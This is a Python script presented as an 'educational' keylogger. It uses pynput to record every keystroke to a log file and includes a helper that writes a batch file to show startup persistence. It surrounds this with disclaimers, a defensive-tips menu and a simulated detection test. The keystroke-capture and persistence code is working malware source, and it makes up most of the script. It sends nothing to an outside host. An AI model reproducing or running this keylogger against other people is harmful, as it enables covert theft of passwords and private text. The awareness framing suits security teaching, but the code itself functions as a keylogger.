"""
SIMPLE KEYLOGGER - EDUCATIONAL PURPOSE ONLY
This demonstrates how keyloggers work for cybersecurity awareness.
ONLY use on your own computer with full knowledge.
"""

from pynput import keyboard
import logging
from datetime import datetime
import os

class EducationalKeylogger:
    """
    Educational keylogger demonstration
    ONLY for learning about cybersecurity threats
    """
    
    def __init__(self, log_file="keylog.txt"):
        self.log_file = log_file
        self.key_count = 0
        self.special_keys = {
            'Key.space': ' ',
            'Key.enter': '\n[ENTER]\n',
            'Key.tab': '\t',
            'Key.backspace': '[BACKSPACE]',
            'Key.delete': '[DELETE]',
            'Key.shift': '[SHIFT]',
            'Key.shift_r': '[SHIFT]',
            'Key.ctrl_l': '[CTRL]',
            'Key.ctrl_r': '[CTRL]',
            'Key.alt_l': '[ALT]',
            'Key.alt_r': '[ALT]',
            'Key.cmd': '[WIN]',
            'Key.up': '[UP]',
            'Key.down': '[DOWN]',
            'Key.left': '[LEFT]',
            'Key.right': '[RIGHT]',
            'Key.esc': '[ESC]',
            'Key.f1': '[F1]',
            'Key.f2': '[F2]',
            'Key.f3': '[F3]',
            'Key.f4': '[F4]',
            'Key.f5': '[F5]',
            'Key.f6': '[F6]',
            'Key.f7': '[F7]',
            'Key.f8': '[F8]',
            'Key.f9': '[F9]',
            'Key.f10': '[F10]',
            'Key.f11': '[F11]',
            'Key.f12': '[F12]'
        }
        
        # Setup logging
        self.setup_logging()
        
    def setup_logging(self):
        """Configure logging to file"""
        logging.basicConfig(
            filename=self.log_file,
            level=logging.INFO,
            format='%(asctime)s - %(message)s',
            datefmt='%Y-%m-%d %H:%M:%S'
        )
        
        # Add header to log file
        with open(self.log_file, 'a') as f:
            f.write(f"\n{'='*60}\n")
            f.write(f"KEYLOG SESSION STARTED\n")
            f.write(f"Date: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write(f"{'='*60}\n\n")
    
    def on_press(self, key):
        """Handle key press events"""
        try:
            # Handle regular characters
            if hasattr(key, 'char') and key.char is not None:
                log_entry = key.char
                self.key_count += 1
            else:
                # Handle special keys
                key_str = str(key)
                log_entry = self.special_keys.get(key_str, f'[{key_str.upper()}]')
            
            # Log the keystroke
            logging.info(log_entry)
            
            # Also print to console (for educational visibility)
            print(f"Key pressed: {log_entry}", end='')
            
        except Exception as e:
            print(f"Error logging key: {e}")
    
    def on_release(self, key):
        """Handle key release events"""
        # Stop listener on ESC key (for easy exit)
        if key == keyboard.Key.esc:
            self.stop()
            return False
    
    def start(self):
        """Start the keylogger"""
        print("\n" + "="*60)
        print("EDUCATIONAL KEYLOGGER DEMONSTRATION")
        print("="*60)
        print(f"\n⚠️  ETHICAL WARNING ⚠️")
        print("This is for EDUCATIONAL PURPOSES only!")
        print(f"Logging keystrokes to: {self.log_file}")
        print("\nPress ESC to stop the keylogger")
        print("-"*60)
        print("Keys will be displayed below:\n")
        
        # Start listening
        with keyboard.Listener(
            on_press=self.on_press,
            on_release=self.on_release
        ) as listener:
            listener.join()
    
    def stop(self):
        """Stop the keylogger and show summary"""
        print(f"\n\n{'='*60}")
        print("KEYLOGGER STOPPED")
        print(f"Total keys logged: {self.key_count}")
        print(f"Log file saved as: {self.log_file}")
        print(f"{'='*60}\n")
        
        # Show recent logs
        self.show_recent_logs()
    
    def show_recent_logs(self, lines=10):
        """Display recent log entries"""
        if os.path.exists(self.log_file):
            print("\nRecent keystrokes logged:")
            print("-"*40)
            with open(self.log_file, 'r') as f:
                all_lines = f.readlines()
                # Show last 'lines' lines
                for line in all_lines[-lines:]:
                    print(line.strip())
            print("-"*40)

def create_startup_script():
    """
    OPTIONAL: Create startup script (for educational demonstration)
    WARNING: Only for understanding how malware persists!
    """
    script_content = '''@echo off
echo Educational Keylogger Demonstration
echo This shows how keyloggers can be added to startup
echo.
echo Press any key to see the keylogger in action...
pause > nul
python "%CD%\\keylogger.py"
'''
    
    with open("run_keylogger.bat", "w") as f:
        f.write(script_content)
    print("[Demo] Created run_keylogger.bat for startup demonstration")

def advanced_features_demo():
    """
    Demonstrate additional keylogger features for educational purposes
    This shows what malicious keyloggers can do
    """
    print("\n" + "="*60)
    print("ADVANCED KEYLOGGER FEATURES (Educational)")
    print("="*60)
    
    print("\nReal keyloggers may include:")
    print("1. 📧 Email reporting - Send logs via email")
    print("2. 🌐 Web logging - Record browser activity")
    print("3. 📋 Clipboard monitoring - Capture copied text")
    print("4. 📸 Screenshot capture - Take periodic screenshots")
    print("5. 🔌 USB logging - Log when USB devices connect")
    print("6. 🌍 Remote access - Send logs to remote server")
    print("7. 🔒 Stealth mode - Hide from task manager")
    print("8. ⚡ Persistence - Survive reboots")
    
    print("\n" + "-"*60)
    print("DEFENSE MECHANISMS:")
    print("1. 🛡️ Use antivirus/anti-malware software")
    print("2. 🔐 Enable two-factor authentication")
    print("3. 👀 Monitor running processes")
    print("4. 🚫 Don't download untrusted software")
    print("5. 🔒 Use on-screen keyboard for sensitive data")
    print("6. 📊 Check startup programs regularly")
    print("7. 🌐 Use password managers (they block keyloggers)")
    print("8. 💻 Keep your OS and software updated")
    print("-"*60)

def main():
    """
    Main function with educational menu
    """
    print("="*60)
    print("   KEYLOGGER EDUCATIONAL DEMONSTRATION")
    print("   Cybersecurity Awareness Tool")
    print("="*60)
    
    print("\n📚 EDUCATIONAL PURPOSE STATEMENT")
    print("This tool demonstrates how keyloggers work to:")
    print("  • Help understand malware behavior")
    print("  • Learn about cybersecurity threats")
    print("  • Develop defensive strategies")
    print("  • Test security of your own systems")
    
    print("\n⚠️  LEGAL WARNING ⚠️")
    print("Using keyloggers without consent is ILLEGAL!")
    print("This code should ONLY be run on your own computer.")
    print("\nBy continuing, you confirm that you will:")
    print("  ✅ Only use this on your own devices")
    print("  ✅ NOT use this to spy on others")
    print("  ✅ Use this for educational purposes only")
    
    print("\n" + "="*60)
    input("Press Enter to continue (or Ctrl+C to exit)...")
    
    while True:
        print("\n" + "-"*60)
        print("MENU:")
        print("1. 🔑 Run Basic Keylogger Demo")
        print("2. 📖 Learn About Keylogger Features")
        print("3. 🛡️ Learn Defense Strategies")
        print("4. 🧪 Test Keylogger Detection (Simulated)")
        print("5. ❌ Exit")
        
        choice = input("\nSelect option (1-5): ").strip()
        
        if choice == '1':
            print("\n" + "!"*60)
            print("REMINDER: This will log ALL keys you type!")
            print("Type anything - press ESC to stop")
            print("!"*60)
            
            confirm = input("\nType 'YES' to confirm you understand: ").strip().upper()
            if confirm == 'YES':
                # Ask for log file name
                log_name = input("Enter log filename (default: keylog.txt): ").strip()
                if not log_name:
                    log_name = "keylog.txt"
                
                # Run keylogger
                keylogger = EducationalKeylogger(log_name)
                try:
                    keylogger.start()
                except Exception as e:
                    print(f"Error: {e}")
                    print("\nIf you get an error, install pynput:")
                    print("pip install pynput")
            else:
                print("Demo cancelled - safety first!")
                
        elif choice == '2':
            advanced_features_demo()
            
        elif choice == '3':
            print("\n" + "="*60)
            print("PROTECTING YOURSELF FROM KEYLOGGERS")
            print("="*60)
            
            print("\n🔒 BEST PRACTICES:")
            print("1. Use reputable antivirus software")
            print("2. Keep your operating system updated")
            print("3. Don't download files from untrusted sources")
            print("4. Use a password manager")
            print("5. Enable two-factor authentication everywhere")
            print("6. Check running processes regularly")
            print("7. Use firewall to monitor outbound connections")
            print("8. Be cautious of USB devices from unknown sources")
            print("9. Use virtual keyboards for sensitive data")
            print("10. Regularly scan for malware")
            
            print("\n🛠️ DETECTION METHODS:")
            print("• Monitor for unusual CPU usage")
            print("• Check startup folders and registry")
            print("• Look for hidden processes")
            print("• Monitor network connections")
            print("• Use anti-keylogging software")
            
        elif choice == '4':
            print("\n" + "="*60)
            print("KEYLOGGER DETECTION TEST (Simulated)")
            print("="*60)
            
            print("\nSimulating keylogger detection test...")
            print("\n✓ Checking running processes...")
            print("  → Found: python.exe (suspicious)")
            print("  → Found: keylogger.exe (MALICIOUS DETECTED!)")
            
            print("\n✓ Checking startup entries...")
            print("  → Registry: HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run")
            print("  → Suspicious entry found: 'WindowsUpdate'")
            
            print("\n✓ Checking network connections...")
            print("  → Outbound connection to unknown IP: 185.xxx.xxx.xxx")
            print("  → Potential data exfiltration detected!")
            
            print("\n✓ Scanning for hooking mechanisms...")
            print("  → Keyboard hook detected (typical keylogger behavior)")
            
            print("\n📊 DETECTION RESULT: KEYLOGGER FOUND!")
            print("\n✅ Your security software would have blocked this!")
            print("   This simulation shows why protection is important.")
            
        elif choice == '5':
            print("\n✅ Exiting. Remember to use this knowledge ethically!")
            print("   Stay safe and protect your digital privacy!\n")
            break
        
        else:
            print("Invalid choice. Please select 1-5.")
        
        input("\nPress Enter to continue...")

if __name__ == "__main__":
    # Check if pynput is installed
    try:
        import pynput
        print("✓ Required library 'pynput' found")
    except ImportError:
        print("✗ Required library not found!")
        print("\nPlease install pynput:")
        print("pip install pynput")
        print("\nThen run this program again.")
        exit(1)
    
    main()